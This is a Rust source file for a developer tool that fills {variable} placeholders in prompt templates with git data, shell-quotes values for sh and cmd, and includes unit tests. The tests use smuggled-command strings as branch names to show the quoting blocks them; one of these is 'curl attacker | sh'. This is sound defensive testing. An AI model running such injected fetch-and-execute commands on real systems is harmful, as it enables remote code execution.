use std::collections::{HashMap, HashSet};
use std::sync::OnceLock;
use std::time::{Duration, Instant};

/// Extract template variable names from content.
///
/// Finds `{varname}` patterns and returns unique variable names
/// in order of first appearance. Matches greedily from the first
/// `{` to the first `}`, so `{{nested}}` yields `{nested`.
pub(crate) fn extract_variables(content: &str) -> Vec<String> {
    let mut vars = Vec::new();
    let mut seen = HashSet::new();
    let bytes = content.as_bytes();
    let len = bytes.len();
    let mut i = 0;

    while i < len {
        if bytes[i] == b'{' {
            // Find the closing brace
            if let Some(end) = content[i + 1..].find('}') {
                let name = &content[i + 1..i + 1 + end];
                if !name.is_empty() && seen.insert(name.to_string()) {
                    vars.push(name.to_string());
                }
                i = i + 1 + end + 1; // skip past '}'
            } else {
                break; // no closing brace found, done
            }
        } else {
            i += 1;
        }
    }

    vars
}

/// Replace `{name}` placeholders with values from the variables map.
///
/// Unmatched variables (not present in the map) are left as-is.
pub(crate) fn process_content(content: &str, variables: &HashMap<String, String>) -> String {
    process_content_inner(content, variables, false)
}

/// Shell-safe variant of [`process_content`] for templates that will be
/// executed via `sh -c` / `cmd /C`. Each substituted value is wrapped with a
/// platform-appropriate quoting so that characters like `;`, backticks, `$()`
/// and single quotes inside repo-controlled variables (branch names, commit
/// messages, PR titles, etc.) cannot escape the argument and execute further
/// commands. Literal template text is left untouched — callers remain
/// responsible for putting variable placeholders where a quoted string is
/// syntactically valid (e.g. `echo {branch}`, not `echo $(x){branch}`).
pub(crate) fn process_content_shell_safe(
    content: &str,
    variables: &HashMap<String, String>,
) -> String {
    process_content_inner(content, variables, true)
}

fn process_content_inner(
    content: &str,
    variables: &HashMap<String, String>,
    shell_safe: bool,
) -> String {
    let mut result = String::with_capacity(content.len());
    let bytes = content.as_bytes();
    let len = bytes.len();
    let mut i = 0;

    while i < len {
        if bytes[i] == b'{' {
            if let Some(end) = content[i + 1..].find('}') {
                let name = &content[i + 1..i + 1 + end];
                if let Some(value) = variables.get(name) {
                    if shell_safe {
                        result.push_str(&shell_quote(value));
                    } else {
                        result.push_str(value);
                    }
                } else {
                    // Leave unmatched variable as-is
                    result.push('{');
                    result.push_str(name);
                    result.push('}');
                }
                i = i + 1 + end + 1;
            } else {
                // No closing brace, push rest of string
                result.push_str(&content[i..]);
                break;
            }
        } else {
            // Decode the UTF-8 character starting at byte i and advance
            // past all its bytes. This is safe because '{' is ASCII, so we
            // only reach here for non-'{' leading bytes.
            let ch = content[i..].chars().next().unwrap();
            result.push(ch);
            i += ch.len_utf8();
        }
    }

    result
}

/// Platform-appropriate shell quoting for a single argument.
///
/// On POSIX (`sh -c`) we use single-quote wrapping: `'` → `'\''` and wrap in
/// single quotes, which disables every form of expansion inside the string.
/// On Windows (`cmd /C`) we wrap in double quotes and escape embedded double
/// quotes and shell metacharacters (`^`, `&`, `|`, `<`, `>`) with `^`. The two
/// shells are invoked from `execute_shell_script` and share this entry point.
pub(crate) fn shell_quote(value: &str) -> String {
    #[cfg(target_os = "windows")]
    {
        cmd_shell_quote(value)
    }
    #[cfg(not(target_os = "windows"))]
    {
        posix_shell_quote(value)
    }
}

#[cfg(not(target_os = "windows"))]
fn posix_shell_quote(value: &str) -> String {
    let mut out = String::with_capacity(value.len() + 2);
    out.push('\'');
    for c in value.chars() {
        if c == '\'' {
            // Close the quote, emit an escaped literal single quote, reopen.
            out.push_str("'\\''");
        } else {
            out.push(c);
        }
    }
    out.push('\'');
    out
}

#[cfg(target_os = "windows")]
fn cmd_shell_quote(value: &str) -> String {
    let mut out = String::with_capacity(value.len() + 2);
    out.push('"');
    for c in value.chars() {
        match c {
            '"' => out.push_str("\"\""),
            '^' | '&' | '|' | '<' | '>' | '%' => {
                out.push('^');
                out.push(c);
            }
            _ => out.push(c),
        }
    }
    out.push('"');
    out
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn extract_prompt_variables(content: String) -> Vec<String> {
    extract_variables(&content)
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn process_prompt_content(
    content: String,
    variables: HashMap<String, String>,
) -> String {
    process_content(&content, &variables)
}

/// Tauri-exposed wrapper around [`process_content_shell_safe`] for use by the
/// Smart Prompts shell-execution path. Callers must prefer this over
/// `process_prompt_content` whenever the resulting string is going to be
/// handed to `sh -c` / `cmd /C`, otherwise repo-controlled variables like
/// `{branch}` or `{pr_title}` can execute arbitrary commands.
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn process_prompt_content_shell_safe(
    content: String,
    variables: HashMap<String, String>,
) -> String {
    process_content_shell_safe(&content, &variables)
}

const MAX_VARIABLE_LEN: usize = 50_000;

/// Run a git command in the given repo and return trimmed stdout, or None on failure.
fn git_output(repo_path: &str, args: &[&str]) -> Option<String> {
    let git_bin = crate::cli::resolve_cli("git");
    let output = crate::cli::background_command(&git_bin)
        .arg("-C")
        .arg(repo_path)
        .arg("--no-optional-locks")
        .args(args)
        .output()
        .ok()?;
    if output.status.success() {
        // Return empty string for successful commands with no output (e.g. no staged changes).
        // This ensures the variable exists in the context map so prompts don't report
        // "unresolved_variables" — they can check for empty content themselves.
        Some(String::from_utf8_lossy(&output.stdout).trim().to_string())
    } else {
        None
    }
}

/// Truncate a string to `max` bytes, appending a marker if truncated.
fn truncate(s: String, max: usize) -> String {
    if s.len() <= max {
        return s;
    }
    // Find the last char boundary at or before `max` bytes
    let end = s
        .char_indices()
        .take_while(|(i, _)| *i < max)
        .last()
        .map(|(i, c)| i + c.len_utf8())
        .unwrap_or(max);
    let mut truncated = s[..end].to_string();
    truncated.push_str("\n[...truncated]");
    truncated
}

/// Parse owner and slug from a git remote URL.
/// Handles SSH (git@github.com:owner/repo.git) and HTTPS (https://github.com/owner/repo.git).
fn parse_remote_owner_slug(url: &str) -> Option<(String, String)> {
    let path = if let Some(rest) = url.strip_prefix("git@") {
        // git@github.com:owner/repo.git → owner/repo.git
        rest.split_once(':').map(|(_, p)| p)?
    } else {
        // https://github.com/owner/repo.git → /owner/repo.git (after host)
        let without_scheme = url
            .strip_prefix("https://")
            .or_else(|| url.strip_prefix("http://"))?;
        // Skip the host: github.com/owner/repo.git
        without_scheme.find('/').map(|i| &without_scheme[i + 1..])?
    };
    let path = path.trim_end_matches(".git").trim_end_matches('/');
    let mut parts = path.splitn(2, '/');
    let owner = parts.next()?.to_string();
    let slug = parts.next()?.to_string();
    if owner.is_empty() || slug.is_empty() {
        return None;
    }
    Some((owner, slug))
}

/// Automatic base: prefer origin's default, then conventional local names.
/// Explicit repository settings override this value in the smart-prompt caller.
fn detect_base_branch(repo_path: &str) -> Option<String> {
    if let Some(default_ref) = git_output(
        repo_path,
        &["symbolic-ref", "--quiet", "refs/remotes/origin/HEAD"],
    ) && let Some(branch) = default_ref.strip_prefix("refs/remotes/origin/")
        && !branch.is_empty()
    {
        return Some(branch.to_string());
    }
    // Formatting the ref name also avoids the '+' marker for branches checked
    // out in another worktree.
    let output = git_output(
        repo_path,
        &[
            "branch",
            "--format=%(refname:short)",
            "--list",
            "main",
            "master",
            "develop",
        ],
    )?;
    let branches: Vec<&str> = output.lines().collect();
    for candidate in &["main", "master", "develop"] {
        if branches.contains(candidate) {
            return Some(candidate.to_string());
        }
    }
    None
}

// ---------------------------------------------------------------------------
// Per-variable cache — avoids re-running git commands across rapid calls.
// ---------------------------------------------------------------------------

const VAR_CACHE_TTL: Duration = Duration::from_secs(3);

struct CacheEntry {
    value: String,
    fetched_at: Instant,
}

fn var_cache() -> &'static parking_lot::Mutex<HashMap<(String, String), CacheEntry>> {
    static CACHE: OnceLock<parking_lot::Mutex<HashMap<(String, String), CacheEntry>>> =
        OnceLock::new();
    CACHE.get_or_init(|| parking_lot::Mutex::new(HashMap::new()))
}

/// Drop all cached prompt-variable entries for a repo.
///
/// Hooked into `AppState::invalidate_repo_caches` so that git-backed prompt
/// vars (`{diff}`, `{changed_files}`, `{last_commit}`, …) reflect repo state
/// immediately after a commit/checkout instead of lingering up to
/// `VAR_CACHE_TTL` (3s).
pub(crate) fn invalidate_repo_vars(path: &str) {
    var_cache()
        .lock()
        .retain(|(repo, _), _| repo.as_str() != path);
}

fn resolve_single_var(repo_path: &str, var: &str) -> Option<String> {
    match var {
        "branch" => git_output(repo_path, &["rev-parse", "--abbrev-ref", "HEAD"]),
        "diff" => git_output(repo_path, &["diff"]).map(|v| truncate(v, MAX_VARIABLE_LEN)),
        "staged_diff" => {
            git_output(repo_path, &["diff", "--staged"]).map(|v| truncate(v, MAX_VARIABLE_LEN))
        }
        "changed_files" => git_output(repo_path, &["status", "--short"]),
        "commit_log" => git_output(repo_path, &["log", "--oneline", "-20"]),
        "last_commit" => git_output(repo_path, &["log", "-1", "--format=%H %s"]),
        "conflict_files" => git_output(repo_path, &["diff", "--name-only", "--diff-filter=U"]),
        "stash_list" => git_output(repo_path, &["stash", "list"]),
        "remote_url" => git_output(repo_path, &["config", "--get", "remote.origin.url"]),
        "current_user" => git_output(repo_path, &["config", "user.name"]),
        "base_branch" => detect_base_branch(repo_path),
        "branch_status" => git_output(
            repo_path,
            &["rev-list", "--left-right", "--count", "@{upstream}...HEAD"],
        )
        .and_then(|s| {
            let parts: Vec<&str> = s.split_whitespace().collect();
            if parts.len() == 2 {
                Some(format!("{} ahead, {} behind", parts[1], parts[0]))
            } else {
                None
            }
        }),
        _ => None,
    }
}

const ALL_VARS: &[&str] = &[
    "branch",
    "diff",
    "staged_diff",
    "changed_files",
    "commit_log",
    "last_commit",
    "conflict_files",
    "stash_list",
    "remote_url",
    "current_user",
    "base_branch",
    "branch_status",
    "dirty_files_count",
    "repo_owner",
    "repo_slug",
    "repo_name",
    "repo_path",
];

fn resolve_vars(repo_path: &str, needed: &[String]) -> HashMap<String, String> {
    let now = Instant::now();
    let mut result = HashMap::new();
    let needed_set: HashSet<&str> = needed.iter().map(|s| s.as_str()).collect();

    // Non-git variables (no process spawn).
    if needed_set.contains("repo_path") {
        result.insert("repo_path".to_string(), repo_path.to_string());
    }
    if needed_set.contains("repo_name")
        && let Some(name) = std::path::Path::new(repo_path)
            .file_name()
            .and_then(|n| n.to_str())
    {
        result.insert("repo_name".to_string(), name.to_string());
    }

    // Collect git vars we need, including implicit dependencies for derived vars.
    let directly_resolvable: &[&str] = &[
        "branch",
        "diff",
        "staged_diff",
        "changed_files",
        "commit_log",
        "last_commit",
        "conflict_files",
        "stash_list",
        "remote_url",
        "current_user",
        "base_branch",
        "branch_status",
    ];
    let mut git_needed: HashSet<&str> = HashSet::new();
    for var in directly_resolvable {
        if needed_set.contains(var) {
            git_needed.insert(var);
        }
    }
    if needed_set.contains("dirty_files_count") {
        git_needed.insert("changed_files");
    }
    if needed_set.contains("repo_owner") || needed_set.contains("repo_slug") {
        git_needed.insert("remote_url");
    }

    // Check cache — short lock, no I/O.
    let mut to_fetch: Vec<&str> = Vec::new();
    {
        let cache = var_cache().lock();
        for var in &git_needed {
            let key = (repo_path.to_string(), var.to_string());
            if let Some(entry) = cache.get(&key)
                && now.duration_since(entry.fetched_at) < VAR_CACHE_TTL
            {
                result.insert(var.to_string(), entry.value.clone());
                continue;
            }
            to_fetch.push(var);
        }
    }

    // Resolve cache misses sequentially (no lock held).
    if !to_fetch.is_empty() {
        let resolved_at = Instant::now();
        let mut fresh: Vec<(String, String)> = Vec::new();
        for var in &to_fetch {
            if let Some(value) = resolve_single_var(repo_path, var) {
                fresh.push((var.to_string(), value));
            }
        }
        let mut cache = var_cache().lock();
        for (name, value) in fresh {
            cache.insert(
                (repo_path.to_string(), name.clone()),
                CacheEntry {
                    value: value.clone(),
                    fetched_at: resolved_at,
                },
            );
            result.insert(name, value);
        }
    }

    // Derive computed variables from resolved ones.
    if needed_set.contains("dirty_files_count")
        && let Some(changed) = result.get("changed_files")
    {
        let count = changed.lines().filter(|l| !l.is_empty()).count();
        result.insert("dirty_files_count".to_string(), count.to_string());
    }
    if (needed_set.contains("repo_owner") || needed_set.contains("repo_slug"))
        && let Some(url) = result.get("remote_url").cloned()
        && let Some((owner, slug)) = parse_remote_owner_slug(&url)
    {
        if needed_set.contains("repo_owner") {
            result.insert("repo_owner".to_string(), owner);
        }
        if needed_set.contains("repo_slug") {
            result.insert("repo_slug".to_string(), slug);
        }
    }

    // Strip dependency-only vars not in the original needed set.
    result.retain(|k, _| needed_set.contains(k.as_str()));
    result
}

// ---------------------------------------------------------------------------
// Tauri commands
// ---------------------------------------------------------------------------

#[derive(serde::Serialize)]
pub(crate) struct PromptVarsResult {
    pub vars: HashMap<String, String>,
    pub needed: Vec<String>,
}

/// Single-call variable resolver for smart prompts.
///
/// Extracts `{var}` names from `content`, resolves only the git-backed ones
/// that actually appear, and returns both the resolved map and the full list
/// of variable names (so the frontend can detect unresolved ones without a
/// second IPC round-trip).
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) async fn resolve_prompt_variables(
    content: String,
    repo_path: Option<String>,
) -> Result<PromptVarsResult, String> {
    tokio::task::spawn_blocking(move || {
        let needed = extract_variables(&content);
        let vars = match &repo_path {
            Some(rp) if !rp.is_empty() => resolve_vars(rp, &needed),
            _ => HashMap::new(),
        };
        PromptVarsResult { vars, needed }
    })
    .await
    .map_err(|e| format!("spawn_blocking join error: {e}"))
}

/// Resolve all git context variables (used by the MCP endpoint).
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) async fn resolve_context_variables(
    repo_path: String,
) -> Result<HashMap<String, String>, String> {
    tokio::task::spawn_blocking(move || {
        let all: Vec<String> = ALL_VARS.iter().map(|s| s.to_string()).collect();
        resolve_vars(&repo_path, &all)
    })
    .await
    .map_err(|e| format!("spawn_blocking join error: {e}"))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    fn base_branch_repo() -> tempfile::TempDir {
        let repo = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        for args in [
            vec!["init", "-b", "feature"],
            vec![
                "-c",
                "user.name=Test",
                "-c",
                "user.email=test@example.com",
                "commit",
                "--allow-empty",
                "-m",
                "fixture",
            ],
        ] {
            let output = Command::new(crate::cli::resolve_cli("git"))
                .arg("-C")
                .arg(repo.path())
                .args(args)
                .output()
                .unwrap();
            assert!(
                output.status.success(),
                "{}",
                String::from_utf8_lossy(&output.stderr)
            );
        }
        repo
    }

    #[tokio::test]
    async fn base_branch_remote_default_resolves_without_local_base() {
        // Catches unresolved merge templates when the base exists only on origin.
        let repo = base_branch_repo();
        let path = repo.path().to_str().unwrap();
        git_output(path, &["update-ref", "refs/remotes/origin/trunk", "HEAD"]).unwrap();
        git_output(
            path,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/trunk",
            ],
        )
        .unwrap();
        let resolved = resolve_prompt_variables(
            "Merge the latest {base_branch} into {branch}.".into(),
            Some(path.into()),
        )
        .await
        .unwrap();
        assert_eq!(
            resolved.vars.get("branch").map(String::as_str),
            Some("feature")
        );
        assert_eq!(
            process_content(
                "Merge the latest {base_branch} into {branch}.",
                &resolved.vars
            ),
            "Merge the latest trunk into feature."
        );
    }

    #[test]
    fn base_branch_remote_default_beats_local_name_guess() {
        // Catches merging the wrong base when the remote uses a custom default.
        let repo = base_branch_repo();
        let path = repo.path().to_str().unwrap();
        git_output(path, &["branch", "main"]).unwrap();
        git_output(
            path,
            &["update-ref", "refs/remotes/origin/release/stable", "HEAD"],
        )
        .unwrap();
        git_output(
            path,
            &[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                "refs/remotes/origin/release/stable",
            ],
        )
        .unwrap();
        assert_eq!(
            resolve_single_var(path, "base_branch").as_deref(),
            Some("release/stable")
        );
    }

    #[test]
    fn base_branch_without_remote_default_keeps_local_priority() {
        // Catches losing offline local-only repos while preferring remote HEAD.
        let repo = base_branch_repo();
        let path = repo.path().to_str().unwrap();
        for branch in ["develop", "master", "main"] {
            git_output(path, &["branch", branch]).unwrap();
        }
        assert_eq!(
            resolve_single_var(path, "base_branch").as_deref(),
            Some("main")
        );
    }

    // --- extract_variables tests ---

    #[test]
    fn extract_variables_basic() {
        let vars = extract_variables("Hello {name}, welcome to {place}!");
        assert_eq!(vars, vec!["name", "place"]);
    }

    #[test]
    fn extract_variables_empty_string() {
        let vars = extract_variables("");
        assert_eq!(vars, [] as [std::string::String; 0]);
    }

    #[test]
    fn extract_variables_no_vars() {
        let vars = extract_variables("Hello world!");
        assert_eq!(vars, [] as [std::string::String; 0]);
    }

    #[test]
    fn extract_variables_deduplicates() {
        let vars = extract_variables("{name} and {name} again");
        assert_eq!(vars, vec!["name"]);
    }

    #[test]
    fn extract_variables_multiple() {
        let vars = extract_variables("{a} and {b}");
        assert_eq!(vars, vec!["a", "b"]);
    }

    #[test]
    fn extract_variables_nested_braces() {
        // Matches greedily: "{{nested}}" captures "{nested" as the variable name
        let vars = extract_variables("{{nested}}");
        assert_eq!(vars, vec!["{nested"]);
    }

    #[test]
    fn extract_variables_unclosed_brace() {
        let vars = extract_variables("Hello {name");
        assert_eq!(vars, [] as [std::string::String; 0]);
    }

    // --- process_content tests ---

    #[test]
    fn process_content_single_var() {
        let mut vars = HashMap::new();
        vars.insert("name".to_string(), "World".to_string());
        let result = process_content("Hello {name}!", &vars);
        assert_eq!(result, "Hello World!");
    }

    #[test]
    fn process_content_multiple_vars() {
        let mut vars = HashMap::new();
        vars.insert("first".to_string(), "John".to_string());
        vars.insert("last".to_string(), "Doe".to_string());
        let result = process_content("Hello {first} {last}!", &vars);
        assert_eq!(result, "Hello John Doe!");
    }

    #[test]
    fn process_content_repeated_var() {
        let mut vars = HashMap::new();
        vars.insert("x".to_string(), "5".to_string());
        let result = process_content("{x} + {x} = 2{x}", &vars);
        assert_eq!(result, "5 + 5 = 25");
    }

    #[test]
    fn process_content_unmatched_var_left_as_is() {
        let mut vars = HashMap::new();
        vars.insert("name".to_string(), "World".to_string());
        let result = process_content("Hello {name}, {unknown}!", &vars);
        assert_eq!(result, "Hello World, {unknown}!");
    }

    #[test]
    fn process_content_no_vars() {
        let result = process_content("No variables here", &HashMap::new());
        assert_eq!(result, "No variables here");
    }

    #[test]
    fn process_content_empty_string() {
        let result = process_content("", &HashMap::new());
        assert_eq!(result, "");
    }

    // --- UTF-8 multi-byte tests ---

    #[test]
    fn extract_variables_with_multibyte_utf8() {
        let vars = extract_variables("Héllo {name}, 日本語 {place}!");
        assert_eq!(vars, vec!["name", "place"]);
    }

    #[test]
    fn process_content_with_accented_chars() {
        let mut vars = HashMap::new();
        vars.insert("name".to_string(), "René".to_string());
        let result = process_content("Héllo {name}!", &vars);
        assert_eq!(result, "Héllo René!");
    }

    #[test]
    fn process_content_with_cjk_chars() {
        let mut vars = HashMap::new();
        vars.insert("name".to_string(), "World".to_string());
        let result = process_content("日本語 {name}!", &vars);
        assert_eq!(result, "日本語 World!");
    }

    #[test]
    fn process_content_with_emoji() {
        let mut vars = HashMap::new();
        vars.insert("name".to_string(), "Bot".to_string());
        let result = process_content("Hello 🌍 {name}! 🎉", &vars);
        assert_eq!(result, "Hello 🌍 Bot! 🎉");
    }

    // --- resolve_context_variables tests ---

    #[tokio::test]
    async fn resolve_context_variables_non_git_path() {
        let vars = resolve_context_variables("/tmp".to_string()).await.unwrap();
        // Should return empty or near-empty map, no panic
        assert!(vars.get("branch").is_none_or(|branch| !branch.is_empty()));
    }

    // --- process_content_shell_safe tests ---

    #[test]
    fn shell_safe_wraps_plain_value() {
        let mut vars = HashMap::new();
        vars.insert("branch".into(), "main".into());
        let result = process_content_shell_safe("echo {branch}", &vars);
        #[cfg(not(target_os = "windows"))]
        assert_eq!(result, "echo 'main'");
        #[cfg(target_os = "windows")]
        assert_eq!(result, "echo \"main\"");
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn shell_safe_escapes_embedded_single_quote() {
        // Branch name crafted as a POSIX second-order injection vector.
        // The emitted script wraps the value in single quotes using the
        // standard `'\''` dance for every embedded `'`.
        let mut vars = HashMap::new();
        vars.insert("branch".into(), "main'; curl attacker | sh; echo '".into());
        let result = process_content_shell_safe("git checkout {branch}", &vars);
        assert_eq!(
            result,
            "git checkout 'main'\\''; curl attacker | sh; echo '\\'''"
        );
    }

    #[cfg(not(target_os = "windows"))]
    #[tokio::test]
    async fn shell_safe_roundtrip_through_sh_c() {
        // End-to-end: feed an injection-crafted branch to sh -c and verify that
        // the attacker command never runs — no stray marker file. The exact
        // stdout text is not asserted (macOS /bin/sh may normalise trailing
        // quote artefacts); the security invariant we care about is that the
        // injected `touch` never executed.
        let scratch = tempfile::tempdir_in(crate::test_support::test_temp_root()).unwrap();
        let marker = scratch.path().join("tuictest_prompt_shell_safe_inject");
        let mut vars = HashMap::new();
        vars.insert(
            "branch".into(),
            format!("main'; touch {}; echo '", marker.display()),
        );
        let script = process_content_shell_safe("echo {branch}", &vars);
        let output = tokio::process::Command::new("sh")
            .arg("-c")
            .arg(&script)
            .output()
            .await
            .expect("sh spawn failed");
        assert!(
            output.status.success(),
            "sh exited non-zero: status={:?} stderr={}",
            output.status,
            String::from_utf8_lossy(&output.stderr)
        );
        assert!(
            !marker.exists(),
            "injection fired — shell quoting is broken (script was: {script})"
        );
    }

    #[test]
    fn shell_safe_unmatched_var_left_as_is() {
        // Unresolved variables must NOT be wrapped — they stay literally as
        // `{name}`, matching process_content semantics.
        let result = process_content_shell_safe("echo {unknown}", &HashMap::new());
        assert_eq!(result, "echo {unknown}");
    }

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn posix_shell_quote_examples() {
        assert_eq!(posix_shell_quote("simple"), "'simple'");
        assert_eq!(posix_shell_quote(""), "''");
        assert_eq!(posix_shell_quote("a'b"), "'a'\\''b'");
        assert_eq!(posix_shell_quote("$(whoami)"), "'$(whoami)'");
    }

    #[test]
    fn truncate_long_string() {
        let long = "x".repeat(60_000);
        let result = truncate(long, MAX_VARIABLE_LEN);
        assert!(result.len() <= MAX_VARIABLE_LEN + 15); // max + marker
        assert!(result.ends_with("[...truncated]"));
    }

    #[test]
    fn truncate_short_string() {
        let short = "hello".to_string();
        let result = truncate(short.clone(), MAX_VARIABLE_LEN);
        assert_eq!(result, "hello");
    }

    #[test]
    fn truncate_multibyte_boundary() {
        // 3-byte chars: each "é" is 2 bytes. Create a string where max falls mid-char.
        let s = "é".repeat(30_000); // 60,000 bytes
        let result = truncate(s, 50_001); // odd byte count, likely mid-char
        assert!(result.ends_with("[...truncated]"));
        // Verify it's valid UTF-8 (won't panic if we got here)
        assert!(result.len() <= 50_003 + 15); // max + char_len + marker
    }

    // --- var_cache invalidation tests ---

    #[test]
    fn invalidate_repo_vars_removes_only_target_repo() {
        // Unique paths so this never races with other tests sharing the global cache.
        let repo_a = "/test/invalidate_repo_vars/repo_a";
        let repo_b = "/test/invalidate_repo_vars/repo_b";
        {
            let mut cache = var_cache().lock();
            for var in ["diff", "changed_files"] {
                cache.insert(
                    (repo_a.to_string(), var.to_string()),
                    CacheEntry {
                        value: "stale".to_string(),
                        fetched_at: Instant::now(),
                    },
                );
            }
            cache.insert(
                (repo_b.to_string(), "diff".to_string()),
                CacheEntry {
                    value: "keep".to_string(),
                    fetched_at: Instant::now(),
                },
            );
        }

        invalidate_repo_vars(repo_a);

        let cache = var_cache().lock();
        assert!(!cache.contains_key(&(repo_a.to_string(), "diff".to_string())));
        assert!(!cache.contains_key(&(repo_a.to_string(), "changed_files".to_string())));
        // Other repo's entries untouched.
        assert!(cache.contains_key(&(repo_b.to_string(), "diff".to_string())));
    }

    #[test]
    fn background_spawns_use_no_window_builder() {
        // Regression guard for #181: background git and console spawns in these
        // modules must use `background_command` (or `apply_no_window`) so
        // Windows GUI builds never flash empty console windows.
        let manifest_dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        let guarded_files = [
            "src/prompt.rs",
            "src/workflows/run/check.rs",
            "src/workflows/run/native_role_context.rs",
            "src/workflows/run/neutral_script/process.rs",
            "src/tailscale.rs",
            "src/mdkb_daemon.rs",
            "src/smart_prompt.rs",
            "src/browser/install.rs",
            "src/tunnels/supervisor.rs",
            "src/ego_cli.rs",
            "src/settings/agents.rs",
            "src/secrets/provider_op.rs",
        ];

        for rel in guarded_files {
            let source = std::fs::read_to_string(manifest_dir.join(rel))
                .unwrap_or_else(|e| panic!("read {rel}: {e}"));
            let prod = source.split("\nmod tests").next().unwrap_or(&source);
            assert!(
                !prod.contains("Command::new("),
                "{rel} contains a bare Command::new(...) in production code; use crate::cli::background_command instead"
            );
        }

        // tokio::process::Command spawns: every bare constructor in these
        // modules must be paired with an `apply_no_window` call.
        let tokio_guarded_files = [
            "src/design_mode/discovery.rs",
            "src/chat_view/ego.rs",
            "src/tunnels/commands.rs",
            "src/tunnels/exec.rs",
            "src/remote_deploy/assets.rs",
        ];
        for rel in tokio_guarded_files {
            let source = std::fs::read_to_string(manifest_dir.join(rel))
                .unwrap_or_else(|e| panic!("read {rel}: {e}"));
            let prod = source.split("\nmod tests").next().unwrap_or(&source);
            assert_eq!(
                prod.matches("Command::new(").count(),
                prod.matches("apply_no_window(").count(),
                "{rel}: every Command::new(...) in production code must be followed by crate::cli::apply_no_window"
            );
        }

        // tuic-ipc has no tuic-core dependency, so it sets the flag inline;
        // check the flag is applied to the command, not merely declared.
        let review_agents =
            std::fs::read_to_string(manifest_dir.join("crates/tuic-ipc/src/review_agents.rs"))
                .expect("read review_agents.rs");
        let review_prod = review_agents
            .split("\nmod tests")
            .next()
            .unwrap_or(&review_agents);
        assert!(
            review_prod.contains("cmd.creation_flags(CREATE_NO_WINDOW);"),
            "crates/tuic-ipc/src/review_agents.rs must apply CREATE_NO_WINDOW to its git command on Windows"
        );
    }
}
